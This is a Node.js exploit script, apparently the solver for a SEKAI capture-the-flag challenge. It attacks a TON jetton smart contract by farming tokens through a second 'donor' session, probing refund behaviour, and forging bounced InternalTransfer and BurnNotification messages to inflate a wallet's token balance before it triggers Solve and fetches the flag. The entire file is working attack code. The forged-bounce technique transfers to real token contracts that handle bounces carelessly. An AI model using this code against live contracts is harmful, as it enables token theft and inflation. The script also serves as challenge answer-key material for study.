#!/usr/bin/env node
'use strict';

const net = require('net');
const tls = require('tls');
const crypto = require('crypto');
const {
  Address,
  beginCell,
  internal,
  toNano,
} = require('@ton/core');
const { keyPairFromSeed } = require('@ton/crypto');
const { TonClient, WalletContractV3R2 } = require('@ton/ton');

const OPS = {
  PLAYER_BONUS: 0x13370002,
  ASK_TO_TRANSFER: 0x0f8a7ea5,
  INTERNAL_TRANSFER: 0x178d4519,
  BURN_NOTIFICATION: 0x7bdd97de,
  BUY: 0x13370003,
  SELL: 0x13370004,
  SOLVE: 0x13370005,
};

function parseArgs(argv) {
  const out = {
    host: process.env.OPEN_WORLD_HOST || '127.0.0.1',
    port: Number(process.env.OPEN_WORLD_PORT || '1337'),
    tls: /^(1|true|yes)$/i.test(process.env.OPEN_WORLD_TLS || ''),
    nonce: process.env.VERIFY_NONCE || '',
    timeoutMs: Number(process.env.OPEN_WORLD_TIMEOUT_MS || '180000'),
  };
  for (let i = 0; i < argv.length; i++) {
    const a = argv[i];
    if (a === '--host') out.host = argv[++i];
    else if (a === '--port') out.port = Number(argv[++i]);
    else if (a === '--tls') out.tls = true;
    else if (a === '--nonce') out.nonce = argv[++i];
    else if (a === '--timeout-ms') out.timeoutMs = Number(argv[++i]);
    else if (a === '--help') {
      console.log('usage: node solve_open_world.js --host HOST --port PORT [--tls] [--nonce N]');
      process.exit(0);
    } else {
      throw new Error(`unknown argument: ${a}`);
    }
  }
  return out;
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function sha256Hex(s) {
  return crypto.createHash('sha256').update(s).digest('hex');
}

function solvePow(prefix, difficulty) {
  const target = '0'.repeat(Number(difficulty));
  for (let i = 0; ; i++) {
    const suffix = i.toString(36);
    if (sha256Hex(prefix + suffix).startsWith(target)) return suffix;
  }
}

function runNcScript(host, port, useTls, onText, timeoutMs) {
  return new Promise((resolve, reject) => {
    const socket = useTls
      ? tls.connect({ host, port, servername: host, rejectUnauthorized: true })
      : net.createConnection({ host, port });
    let output = '';
    let closed = false;
    const timer = setTimeout(() => {
      socket.destroy();
      reject(new Error(`nc interaction timed out after ${timeoutMs} ms`));
    }, timeoutMs);

    socket.setEncoding('utf8');
    socket.on('data', (chunk) => {
      output += chunk;
      try {
        onText(output, socket);
      } catch (e) {
        clearTimeout(timer);
        socket.destroy();
        reject(e);
      }
    });
    socket.on('connect', () => {});
    socket.on('error', (e) => {
      clearTimeout(timer);
      if (!closed) reject(e);
    });
    socket.on('close', () => {
      closed = true;
      clearTimeout(timer);
      resolve(output);
    });
  });
}

async function requestSession(host, port, useTls, timeoutMs) {
  let sentNew = false;
  let sentPow = false;
  const output = await runNcScript(host, port, useTls, (text, socket) => {
    if (!sentNew && text.includes('action? ')) {
      sentNew = true;
      socket.write('new\n');
    }
    if (!sentPow && text.includes('YOUR_INPUT = ')) {
      const m = text.match(/sha256\("([0-9a-f]+)" \+ YOUR_INPUT\) must start with (\d+) bytes zeros/);
      if (!m) throw new Error(`could not parse PoW challenge from:\n${text}`);
      sentPow = true;
      socket.write(`${solvePow(m[1], Number(m[2]))}\n`);
    }
  }, timeoutMs);

  const fields = {};
  for (const line of output.split(/\r?\n/)) {
    const m = line.match(/^([^:]+):\s*(.+)$/);
    if (m) fields[m[1].trim()] = m[2].trim();
  }
  for (const key of ['uuid', 'challenge contract', 'api v2', 'your wallet id', 'seed']) {
    if (!fields[key]) throw new Error(`missing ${key} in session output:\n${output}`);
  }
  return {
    raw: output,
    uuid: fields.uuid,
    challenge: fields['challenge contract'],
    apiV2: fields['api v2'].replace(/\/$/, ''),
    walletId: Number(fields['your wallet id']),
    seedHex: fields.seed,
  };
}

async function requestFlag(host, port, useTls, uuid, timeoutMs) {
  let sentAction = false;
  let sentUuid = false;
  const output = await runNcScript(host, port, useTls, (text, socket) => {
    if (!sentAction && text.includes('action? ')) {
      sentAction = true;
      socket.write('flag\n');
    }
    if (!sentUuid && text.includes('uuid? ')) {
      sentUuid = true;
      socket.write(`${uuid}\n`);
    }
  }, timeoutMs);
  const m = output.match(/SEKAI\{[^}]+\}/);
  if (!m) throw new Error(`flag not found in output:\n${output}`);
  return { flag: m[0], raw: output };
}

async function waitFor(label, timeoutMs, fn) {
  const start = Date.now();
  let lastError;
  while (Date.now() - start < timeoutMs) {
    try {
      const value = await fn();
      if (value) return value;
    } catch (e) {
      lastError = e;
    }
    await sleep(1500);
  }
  throw new Error(`timed out waiting for ${label}${lastError ? `; last error: ${lastError.message}` : ''}`);
}

async function waitSeqno(wallet, oldSeqno) {
  await waitFor(`wallet seqno > ${oldSeqno}`, 60000, async () => {
    const seqno = await wallet.getSeqno();
    return seqno > oldSeqno ? seqno : null;
  });
}

async function sendWalletMessage(wallet, sender, message) {
  const seqno = await wallet.getSeqno();
  await sender.send(message);
  await waitSeqno(wallet, seqno);
}

async function sendRawWalletMessage(wallet, secretKey, message) {
  const seqno = await wallet.getSeqno();
  const transfer = wallet.createTransfer({
    seqno,
    secretKey,
    messages: [message],
  });
  await wallet.send(transfer);
  await waitSeqno(wallet, seqno);
}

function playerBonusBody() {
  return beginCell().storeUint(OPS.PLAYER_BONUS, 32).endCell();
}

function forgedBouncedInternalTransferBody(amount) {
  return beginCell()
    .storeUint(0xffffffff, 32)
    .storeUint(OPS.INTERNAL_TRANSFER, 32)
    .storeUint(0, 64)
    .storeCoins(amount)
    .storeAddress(null)
    .storeAddress(null)
    .storeCoins(0)
    .endCell();
}

function forgedBouncedBurnNotificationBody(amount, player) {
  return beginCell()
    .storeUint(0xffffffff, 32)
    .storeUint(OPS.BURN_NOTIFICATION, 32)
    .storeUint(0, 64)
    .storeCoins(amount)
    .storeAddress(player)
    .storeAddress(null)
    .endCell();
}

async function sendForgedBounce(wallet, secretKey, target, body) {
  const msg = internal({
    to: target,
    value: toNano('0.03'),
    bounce: false,
    body,
  });
  msg.info.bounced = true;
  await sendRawWalletMessage(wallet, secretKey, msg);
}

function transferWithPayloadBody(jettonAmount, challengeAddress, responseAddress, payloadOpcode) {
  return beginCell()
    .storeUint(OPS.ASK_TO_TRANSFER, 32)
    .storeUint(0, 64)
    .storeCoins(jettonAmount)
    .storeAddress(challengeAddress)
    .storeAddress(responseAddress)
    .storeMaybeRef(null)
    .storeCoins(toNano('0.02'))
    .storeSlice(beginCell().storeUint(payloadOpcode, 32).endCell().beginParse())
    .endCell();
}

function transferSolveBody(challengeAddress, responseAddress) {
  return transferWithPayloadBody(100n, challengeAddress, responseAddress, OPS.SOLVE);
}

function transferSellBody(challengeAddress, responseAddress, amount) {
  return transferWithPayloadBody(amount, challengeAddress, responseAddress, OPS.SELL);
}

function buyBody(amount) {
  return beginCell()
    .storeUint(OPS.BUY, 32)
    .storeCoins(amount)
    .endCell();
}

function stackAddress(result) {
  return result.stack.readAddress();
}

async function getMinter(client, challenge) {
  return stackAddress(await client.runMethod(challenge, 'minter'));
}

async function getWalletAddress(client, minter, owner) {
  const ownerCell = beginCell().storeAddress(owner).endCell();
  return stackAddress(await client.runMethod(minter, 'get_wallet_address', [
    { type: 'slice', cell: ownerCell },
  ]));
}

async function getJettonBalance(client, walletAddress) {
  const result = await client.runMethod(walletAddress, 'get_wallet_data');
  return result.stack.readBigNumber();
}

async function getTonBalance(client, address) {
  return client.getBalance(address).catch(() => null);
}

async function isSolved(client, challenge) {
  const result = await client.runMethod(challenge, 'isSolved');
  return result.stack.readBigNumber() !== 0n;
}

function openPlayerWallet(client, session) {
  const seed = Buffer.from(session.seedHex, 'hex');
  const keyPair = keyPairFromSeed(seed);
  const wallet = client.open(WalletContractV3R2.create({
    workchain: -1,
    publicKey: keyPair.publicKey,
    walletId: session.walletId,
  }));
  return {
    keyPair,
    wallet,
    sender: wallet.sender(keyPair.secretKey),
    player: wallet.address,
    challenge: Address.parse(session.challenge),
  };
}

async function exploitSession(session, args) {
  const timeoutMs = args.timeoutMs;
  const client = new TonClient({ endpoint: `${session.apiV2}/jsonRPC`, timeout: 60000 });
  const { keyPair, wallet, sender, player, challenge } = openPlayerWallet(client, session);

  console.log(`[+] uuid=${session.uuid}`);
  console.log(`[+] challenge=${challenge.toString()}`);
  console.log(`[+] api=${session.apiV2}`);
  console.log(`[+] player=${player.toString()}`);

  const minter = await waitFor('challenge minter getter', timeoutMs, async () => getMinter(client, challenge));
  const playerJetton = await getWalletAddress(client, minter, player);
  console.log(`[+] minter=${minter.toString()}`);
  console.log(`[+] player jetton wallet=${playerJetton.toString()}`);

  const beforeTon = await getTonBalance(client, player);
  if (beforeTon !== null) console.log(`[.] player TON before bonus: ${beforeTon}`);
  console.log('[+] claiming one legitimate PlayerBonus');
  await sendWalletMessage(wallet, sender, {
    to: challenge,
    value: toNano('0.15'),
    bounce: true,
    body: playerBonusBody(),
  });
  const afterTon = await getTonBalance(client, player);
  if (afterTon !== null) console.log(`[.] player TON after bonus: ${afterTon}`);

  let currentJettons = await waitFor('player jetton balance >= 50', timeoutMs, async () => {
    const b = await getJettonBalance(client, playerJetton);
    console.log(`[.] jetton balance=${b}`);
    return b >= 50n ? b : null;
  });

  if (currentJettons < 100n) {
    console.log('[+] launching donor session to farm TON on the shared localchain');
    const donor = await requestSession(args.host, args.port, args.tls, args.timeoutMs);
    const donorCtx = openPlayerWallet(client, donor);
    const donorMinter = await waitFor('donor minter getter', timeoutMs, async () => getMinter(client, donorCtx.challenge));
    const donorJetton = await getWalletAddress(client, donorMinter, donorCtx.player);
    console.log(`[+] donor uuid=${donor.uuid}`);
    console.log(`[+] donor challenge=${donorCtx.challenge.toString()}`);
    console.log(`[+] donor player=${donorCtx.player.toString()}`);
    console.log(`[+] donor jetton wallet=${donorJetton.toString()}`);

    console.log('[+] donor claiming one PlayerBonus');
    await sendWalletMessage(donorCtx.wallet, donorCtx.sender, {
      to: donorCtx.challenge,
      value: toNano('0.15'),
      bounce: true,
      body: playerBonusBody(),
    });
    await waitFor('donor jetton balance >= 50', timeoutMs, async () => {
      const b = await getJettonBalance(client, donorJetton);
      console.log(`[.] donor jetton balance=${b}`);
      return b >= 50n ? b : null;
    });

    console.log('[+] donor selling 50 donor-jettons for TON');
    await sendWalletMessage(donorCtx.wallet, donorCtx.sender, {
      to: donorJetton,
      value: toNano('0.20'),
      bounce: true,
      body: transferSellBody(donorCtx.challenge, donorCtx.player, 50n),
    });
    const donorTon = await waitFor('donor sell payout', timeoutMs, async () => {
      const b = await getTonBalance(client, donorCtx.player);
      if (b !== null) console.log(`[.] donor TON=${b}`);
      return b !== null && b > toNano('90') ? b : null;
    });

    const topUp = toNano('100.00');
    if (donorTon <= topUp + toNano('0.10')) {
      throw new Error(`donor payout too small to top up target: ${donorTon}`);
    }
    console.log(`[+] donor sending ${topUp} nanotons to target player`);
    await sendWalletMessage(donorCtx.wallet, donorCtx.sender, {
      to: player,
      value: topUp,
      bounce: false,
      body: beginCell().endCell(),
    });
    await waitFor('target TON top-up', timeoutMs, async () => {
      const b = await getTonBalance(client, player);
      if (b !== null) console.log(`[.] target TON=${b}`);
      return b !== null && b > toNano('100') ? b : null;
    });

    console.log('[+] target buying missing 50 target-jettons');
    await sendWalletMessage(wallet, sender, {
      to: challenge,
      value: toNano('100.20'),
      bounce: true,
      body: buyBody(50n),
    });
    currentJettons = await waitFor('target jetton balance >= 100 after funded Buy(50)', timeoutMs, async () => {
      const b = await getJettonBalance(client, playerJetton);
      console.log(`[.] jetton balance=${b}`);
      return b >= 100n ? b : null;
    }).catch(() => currentJettons);
  }

  if (currentJettons < 100n) {
    const tonBeforeBuyZero = await getTonBalance(client, player);
    if (tonBeforeBuyZero !== null) console.log(`[.] player TON before Buy(0): ${tonBeforeBuyZero}`);
    console.log('[+] probing Buy(0) refund behavior');
    await sendWalletMessage(wallet, sender, {
      to: challenge,
      value: toNano('0.20'),
      bounce: true,
      body: buyBody(0n),
    });
    const tonAfterBuyZero = await waitFor('Buy(0) refund', 45000, async () => {
      const b = await getTonBalance(client, player);
      if (b !== null) console.log(`[.] player TON after Buy(0) poll: ${b}`);
      return tonBeforeBuyZero !== null && b !== null && b > tonBeforeBuyZero ? b : null;
    }).catch(async () => getTonBalance(client, player));
    if (tonAfterBuyZero !== null) console.log(`[.] player TON after Buy(0): ${tonAfterBuyZero}`);

    const buy50Value = toNano('100.20');
    if (tonAfterBuyZero !== null && tonAfterBuyZero > buy50Value + toNano('0.10')) {
      console.log('[+] Buy(0) refund can fund Buy(50); buying missing 50 jettons');
      await sendWalletMessage(wallet, sender, {
        to: challenge,
        value: buy50Value,
        bounce: true,
        body: buyBody(50n),
      });
      currentJettons = await waitFor('player jetton balance >= 100 after Buy(50)', timeoutMs, async () => {
        const b = await getJettonBalance(client, playerJetton);
        console.log(`[.] jetton balance=${b}`);
        return b >= 100n ? b : null;
      }).catch(() => currentJettons);
    }
  }

  if (currentJettons < 100n) {
    console.log('[+] forging bounced InternalTransferStep to restore 50 jettons');
    await sendForgedBounce(wallet, keyPair.secretKey, playerJetton, forgedBouncedInternalTransferBody(50n));
    currentJettons = await waitFor('player jetton balance >= 100 after forged bounce', 25000, async () => {
      const b = await getJettonBalance(client, playerJetton);
      console.log(`[.] jetton balance=${b}`);
      return b >= 100n ? b : null;
    }).catch(() => currentJettons);
  }

  if (currentJettons < 100n) {
    console.log('[+] forging bounced BurnNotificationForMinter to restore 50 jettons');
    await sendForgedBounce(wallet, keyPair.secretKey, playerJetton, forgedBouncedBurnNotificationBody(50n, player));
    currentJettons = await waitFor('player jetton balance >= 100 after forged burn bounce', 25000, async () => {
      const b = await getJettonBalance(client, playerJetton);
      console.log(`[.] jetton balance=${b}`);
      return b >= 100n ? b : null;
    }).catch(() => currentJettons);
  }

  if (currentJettons < 100n) {
    console.log('[+] fallback: selling 50 jettons to test payout size');
    const tonBeforeSell = await getTonBalance(client, player);
    if (tonBeforeSell !== null) console.log(`[.] player TON before sell: ${tonBeforeSell}`);
    await sendWalletMessage(wallet, sender, {
      to: playerJetton,
      value: toNano('0.20'),
      bounce: true,
      body: transferSellBody(challenge, player, 50n),
    });
    const tonAfterSell = await waitFor('sell payout', 60000, async () => {
      const b = await getTonBalance(client, player);
      if (b !== null) console.log(`[.] player TON after sell poll: ${b}`);
      return tonBeforeSell !== null && b !== null && b > tonBeforeSell + toNano('90') ? b : null;
    }).catch(async () => getTonBalance(client, player));
    if (tonAfterSell !== null) console.log(`[.] player TON after sell: ${tonAfterSell}`);

    const buyValue = toNano('200.30');
    const buy50Value = toNano('100.20');
    if (tonAfterSell !== null && tonAfterSell > buyValue + toNano('0.10')) {
      console.log('[+] sell payout can fund Buy(100); buying 100 jettons');
      await sendWalletMessage(wallet, sender, {
        to: challenge,
        value: buyValue,
        bounce: true,
        body: buyBody(100n),
      });
      currentJettons = await waitFor('player jetton balance >= 100 after buy', timeoutMs, async () => {
        const b = await getJettonBalance(client, playerJetton);
        console.log(`[.] jetton balance=${b}`);
        return b >= 100n ? b : null;
      }).catch(() => currentJettons);
    } else if (tonAfterSell !== null && tonAfterSell > buy50Value + toNano('0.10')) {
      console.log('[+] sell payout can fund Buy(50); testing refund behavior');
      await sendWalletMessage(wallet, sender, {
        to: challenge,
        value: buy50Value,
        bounce: true,
        body: buyBody(50n),
      });
      currentJettons = await waitFor('player jetton balance >= 50 after buy', timeoutMs, async () => {
        const b = await getJettonBalance(client, playerJetton);
        console.log(`[.] jetton balance=${b}`);
        return b >= 50n ? b : null;
      }).catch(() => currentJettons);
      const tonAfterBuy50 = await getTonBalance(client, player);
      if (tonAfterBuy50 !== null) console.log(`[.] player TON after Buy(50): ${tonAfterBuy50}`);
      if (currentJettons >= 50n && tonAfterBuy50 !== null && tonAfterBuy50 > buy50Value + toNano('0.10')) {
        console.log('[+] refund left enough TON for a second Buy(50)');
        await sendWalletMessage(wallet, sender, {
          to: challenge,
          value: buy50Value,
          bounce: true,
          body: buyBody(50n),
        });
        currentJettons = await waitFor('player jetton balance >= 100 after second buy', timeoutMs, async () => {
          const b = await getJettonBalance(client, playerJetton);
          console.log(`[.] jetton balance=${b}`);
          return b >= 100n ? b : null;
        }).catch(() => currentJettons);
      } else {
        console.log('[.] Buy(50) did not leave enough TON for another Buy(50)');
      }
    } else {
      console.log('[.] sell payout cannot fund Buy(100)');
    }
  }

  const balance = await waitFor('player jetton balance >= 100', timeoutMs, async () => {
    const b = await getJettonBalance(client, playerJetton);
    console.log(`[.] jetton balance=${b}`);
    return b >= 100n ? b : null;
  });
  console.log(`[+] ready balance=${balance}`);

  for (let attempt = 1; attempt <= 3; attempt++) {
    console.log(`[+] sending Solve transfer attempt ${attempt}/3`);
    await sendWalletMessage(wallet, sender, {
      to: playerJetton,
      value: toNano('0.20'),
      bounce: true,
      body: transferSolveBody(challenge, player),
    });
    const solved = await waitFor('isSolved true after transfer', 20000, async () => {
      return (await isSolved(client, challenge)) ? true : null;
    }).catch(() => false);
    if (solved) {
      console.log('[+] isSolved=true');
      return;
    }
    console.log('[.] not solved yet; waiting before retry');
    await sleep(3000);
  }

  throw new Error('Solve transfer did not flip isSolved');
}

async function main() {
  const args = parseArgs(process.argv.slice(2));
  console.log(`[+] connecting to ${args.host}:${args.port}${args.tls ? ' (tls)' : ''}`);
  const session = await requestSession(args.host, args.port, args.tls, args.timeoutMs);
  await exploitSession(session, args);
  const { flag } = await requestFlag(args.host, args.port, args.tls, session.uuid, args.timeoutMs);
  console.log(`FLAG=${flag}`);
  if (args.nonce) console.log(`SOLVER_NONCE=${args.nonce}`);
}

main().catch((e) => {
  console.error(`[!] ${e.stack || e.message || e}`);
  process.exit(1);
});
